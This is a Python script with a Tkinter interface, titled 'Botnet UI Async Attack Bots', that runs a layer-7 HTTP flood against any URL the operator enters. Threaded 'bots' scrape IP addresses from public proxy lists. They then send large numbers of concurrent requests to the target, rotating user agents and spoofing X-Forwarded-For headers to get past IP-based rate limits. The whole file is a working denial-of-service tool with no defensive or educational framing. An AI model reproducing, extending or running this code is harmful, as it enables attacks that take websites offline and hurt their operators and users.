import tkinter as tk
from tkinter import messagebox
from tkinter.scrolledtext import ScrolledText
import threading
import queue
import asyncio
import aiohttp
import random
import re
import itertools

UserAgents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",

]

ip_list_urls = [
    "https://www.us-proxy.org",
    "https://www.socks-proxy.net",
    "https://proxyscrape.com/free-proxy-list",
    
]

async def fetch_ip_addresses(url):
    async with aiohttp.ClientSession() as session:
        try:
            async with session.get(url) as response:
                text = await response.text()
                ip_addresses = re.findall(r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b", text)
                return ip_addresses
        except:
            return []

async def get_all_ips():
    tasks = [fetch_ip_addresses(url) for url in ip_list_urls]
    ip_lists = await asyncio.gather(*tasks)
    return [ip for sublist in ip_lists for ip in sublist]

async def send_request(session, target_url, ip_address, output_callback):
    headers = {"User-Agent": random.choice(UserAgents), "X-Forwarded-For": ip_address}
    try:
        async with session.get(target_url, headers=headers) as response:
            output_callback(f"fsociety@root {target_url} from IP: {ip_address} - Status: {response.status}\n")
    except Exception as e:
        output_callback(f"Request error: {e}\n")

async def attack(target_url, num_requests, output_callback):
    ip_list = await get_all_ips()
    if not ip_list:
        output_callback("Failed to fetch IP list.\n")
        return
    ip_cycle = itertools.cycle(ip_list)
    async with aiohttp.ClientSession() as session:
        tasks = [send_request(session, target_url, next(ip_cycle), output_callback) for _ in range(num_requests)]
        await asyncio.gather(*tasks)

class Bot(threading.Thread):
    def __init__(self, bot_id, command_queue, output_queue):
        super().__init__(daemon=True)
        self.bot_id = bot_id
        self.command_queue = command_queue
        self.output_queue = output_queue

    def run(self):
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        while True:
            cmd = self.command_queue.get()
            if cmd is None:
                break

            parts = cmd.split()
            if len(parts) != 2:
                self.output_queue.put((self.bot_id, "Invalid command format. Use: <target_url> <num_requests>\n"))
                self.command_queue.task_done()
                continue
            target_url, num_requests_str = parts
            try:
                num_requests = int(num_requests_str)
            except:
                self.output_queue.put((self.bot_id, "Number of requests must be an integer\n"))
                self.command_queue.task_done()
                continue

            def output_callback(text):
                self.output_queue.put((self.bot_id, text))

            self.output_queue.put((self.bot_id, f"Bot starting attack on {target_url} with {num_requests} requests\n"))
            loop.run_until_complete(attack(target_url, num_requests, output_callback))
            self.command_queue.task_done()
            self.output_queue.put((self.bot_id, "Attack finished.\n"))

class BotnetUI:
    def __init__(self, root):
        self.root = root
        root.title("Botnet UI Async Attack Bots")

        self.command_queue = queue.Queue()
        self.output_queue = queue.Queue()
        self.bots = []

        frame_top = tk.Frame(root)
        frame_top.pack(pady=5)

        tk.Label(frame_top, text="Number of bots:").pack(side=tk.LEFT)
        self.bot_count_var = tk.StringVar(value="3")
        self.bot_count_entry = tk.Entry(frame_top, textvariable=self.bot_count_var, width=5)
        self.bot_count_entry.pack(side=tk.LEFT, padx=5)

        self.start_bots_btn = tk.Button(frame_top, text="Start Bots", command=self.start_bots)
        self.start_bots_btn.pack(side=tk.LEFT, padx=5)

        frame_cmd = tk.Frame(root)
        frame_cmd.pack(pady=5)

        tk.Label(frame_cmd, text="Enter command (<url> <num_requests>):").pack(side=tk.LEFT)
        self.cmd_entry = tk.Entry(frame_cmd, width=50)
        self.cmd_entry.pack(side=tk.LEFT, padx=5)
        self.cmd_entry.bind("<Return>", self.send_command)

        self.send_btn = tk.Button(frame_cmd, text="Send Command", command=self.send_command)
        self.send_btn.pack(side=tk.LEFT)

        self.output_text = ScrolledText(root, width=80, height=20, state='disabled')
        self.output_text.pack(pady=10)

        self.root.after(100, self.update_output)

    def start_bots(self):
        if self.bots:
            messagebox.showinfo("Info", "Bots already started.")
            return

        try:
            count = int(self.bot_count_var.get())
            if count <= 0:
                raise ValueError()
        except ValueError:
            messagebox.showerror("Error", "Enter a valid positive integer for bot count.")
            return

        for i in range(count):
            bot = Bot(i+1, self.command_queue, self.output_queue)
            bot.start()
            self.bots.append(bot)

        self.append_text(f"Started {count} bots.\n")

    def send_command(self, event=None):
        if not self.bots:
            messagebox.showwarning("Warning", "Start bots first!")
            return

        cmd = self.cmd_entry.get().strip()
        if not cmd:
            return

        self.append_text(f"Sending command to all bots: {cmd}\n")
        for _ in self.bots:
            self.command_queue.put(cmd)
        self.cmd_entry.delete(0, tk.END)

    def append_text(self, text):
        self.output_text.config(state='normal')
        self.output_text.insert(tk.END, text)
        self.output_text.see(tk.END)
        self.output_text.config(state='disabled')

    def update_output(self):
        while not self.output_queue.empty():
            bot_id, msg = self.output_queue.get()
            self.append_text(f"[Bot #{bot_id}] {msg}")
        self.root.after(100, self.update_output)

    def on_close(self):
        for _ in self.bots:
            self.command_queue.put(None)
        self.root.destroy()

if __name__ == "__main__":
    root = tk.Tk()
    app = BotnetUI(root)
    root.protocol("WM_DELETE_WINDOW", app.on_close)
    root.mainloop()
